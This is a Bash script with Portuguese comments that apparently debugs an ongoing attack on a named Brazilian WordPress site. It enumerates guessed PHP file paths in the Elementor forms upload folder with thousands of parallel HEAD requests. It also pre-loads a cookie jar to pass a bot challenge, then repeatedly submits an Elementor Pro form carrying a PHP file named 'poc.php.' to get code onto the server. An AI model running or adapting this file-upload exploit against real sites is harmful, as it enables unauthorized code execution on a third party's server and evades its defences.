#!/usr/bin/env bash
# diag3 - bissecao do "sprint v5 cego": qual elo quebrou?
# T0 oracle HEAD | T1 xargs+b.txt (estilo v3/v4) | T2 split+xargs (estilo sprint v5)
# T3 curl-Z+k.cfg em parte do split (estilo sweep3/4/sniper) | T4 pipeline sprint exato (4800)
# T5 burst POST com cookie jar x3 (desafia jschallenge?) | T5b POST urlencoded sem arquivo
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvgd"; mkdir -p "$OUT"
PFX=6b17beec
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/diag3.log"; }

log "=== DIAG3 START ==="
# T0: o oraculo HEAD vive deste IP?
h1=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}index.php/")
h2=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}deadbeef0.php/")
log "T0 oracle HEAD: existe=$h1 ausente=$h2"

# T1: xargs + b.txt printf-style (o que funcionou nos sprints v3/v4)
: > "$OUT/b.txt"
for i in $(seq 0 11); do printf '%s%05x.php/\n' "$FORMS$PFX" "$i" >> "$OUT/b.txt"; done
res=$(xargs -a "$OUT/b.txt" -n 1 -P 4 curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>&1)
n=$(printf '%s' "$res" | grep -c . || true)
log "T1 xargs+b.txt: linhas=$n :: $(printf '%s' "$res" | head -3 | tr '\n' ' ')"

# T2: split + xargs na parte (reproducao exata do sprint v5)
: > "$OUT/m.txt"
for i in $(seq 0 47); do printf '%s%05x.php/\n' "$FORMS$PFX" "$i" >> "$OUT/m.txt"; done
shuf "$OUT/m.txt" > "$OUT/s.txt" 2>/dev/null || sort -R "$OUT/m.txt" > "$OUT/s.txt"
rm -f "$OUT"/spm_*
split -l 24 -d -a 4 "$OUT/s.txt" "$OUT/spm_"
np=$(ls "$OUT"/spm_* 2>/dev/null | wc -l)
log "T2 split: partes=$np primeira_head=$(head -1 "$OUT/spm_0000" 2>/dev/null)"
res2=$(xargs -a "$OUT/spm_0000" -n 1 -P 4 curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>&1)
n2=$(printf '%s' "$res2" | grep -c . || true)
log "T2 xargs em parte: linhas=$n2 :: $(printf '%s' "$res2" | head -3 | tr '\n' ' ')"

# T3: k.cfg + curl -Z na MESMA parte (estilo sweep3/4/sniper)
: > "$OUT/k.cfg"
while read -r u; do printf 'url = "%s"\n' "$u" >> "$OUT/k.cfg"; done < "$OUT/spm_0000"
res3=$(curl -s -Z --parallel-max 8 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>&1)
n3=$(printf '%s' "$res3" | grep -c . || true)
log "T3 curl-Z k.cfg: linhas=$n3 :: $(printf '%s' "$res3" | head -3 | tr '\n' ' ')"

# T4: pipeline sprint EXATO em escala (4800 urls -> shuf -> split -> probe 1 parte)
: > "$OUT/m4.txt"
for ((i=0;i<4800;i++)); do printf '%s%05x.php/\n' "$FORMS$PFX" "$i"; done > "$OUT/m4.txt"
shuf "$OUT/m4.txt" > "$OUT/s4.txt" 2>/dev/null || sort -R "$OUT/m4.txt" > "$OUT/s4.txt"
rm -f "$OUT"/sq_*
split -l 24 -d -a 4 "$OUT/s4.txt" "$OUT/sq_"
log "T4 pipeline 4800: partes=$(ls "$OUT"/sq_* 2>/dev/null | wc -l)"
res4=$(xargs -a "$OUT/sq_0000" -n 1 -P 4 curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>&1)
log "T4 probe parte: linhas=$(printf '%s' "$res4" | grep -c . || true) :: $(printf '%s' "$res4" | head -2 | tr '\n' ' ')"

# T5: burst com cookie jar, 3 tentativas (challenge resolve?)
printf '<?php echo "RVG-POC | diag3\\n"; ?>' > "$OUT/p1.php"
J="$OUT/cj.txt"; : > "$J"
for ((w=0;w<12;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" -b "$J" -c "$J" "$BASE/"; done
post1(){ curl -s --max-time 90 -A "$UA" -b "$J" -c "$J" -X POST "$AJAX" \
  -F action=elementor_pro_forms_send_form -F post_id=47 -F form_id=29ea748 -F queried_id=47 \
  -F "form_fields[name]=Teste" -F "form_fields[email]=d@example.com.br" \
  -F "form_fields[message]=diag3" -F "form_fields[assunto_ouvidoria]=Elogio" \
  -F "form_fields[tipo_pessoa]=Pessoa fisica" -F "form_fields[field_1c798fe]=12.345.678/0001-90" \
  -F "form_fields[field_9860879]=12.345.678/0001-90" \
  -F "form_fields[field_15bd7d3]=62-99999-9999" \
  -F "form_fields[field_57eeea8][]=@$OUT/p1.php;filename=poc.php." | head -c 260; }
b1=$(post1); log "T5 burst#1 (jar): $(printf '%s' "$b1" | tr '\n' ' ')"
b2=$(post1); log "T5 burst#2 (jar reuso): $(printf '%s' "$b2" | tr '\n' ' ')"
sleep 35
b3=$(post1); log "T5 burst#3 (+35s): $(printf '%s' "$b3" | tr '\n' ' ')"

# T5b: POST urlencoded SEM arquivo (challenge e multipart-especifico?)
u1=$(curl -s --max-time 60 -A "$UA" -X POST "$AJAX" \
  -d action=elementor_pro_forms_send_form -d post_id=47 -d form_id=29ea748 -d queried_id=47 \
  --data-urlencode "form_fields[name]=Teste" --data-urlencode "form_fields[email]=d@example.com.br" \
  --data-urlencode "form_fields[message]=diag3" --data-urlencode "form_fields[assunto_ouvidoria]=Elogio" \
  --data-urlencode "form_fields[tipo_pessoa]=Pessoa fisica" --data-urlencode "form_fields[field_1c798fe]=12.345.678/0001-90" \
  --data-urlencode "form_fields[field_9860879]=12.345.678/0001-90" --data-urlencode "form_fields[field_15bd7d3]=62-99999-9999" | head -c 260)
log "T5b POST urlencoded: $(printf '%s' "$u1" | tr '\n' ' ')"
log "=== DIAG3 END ==="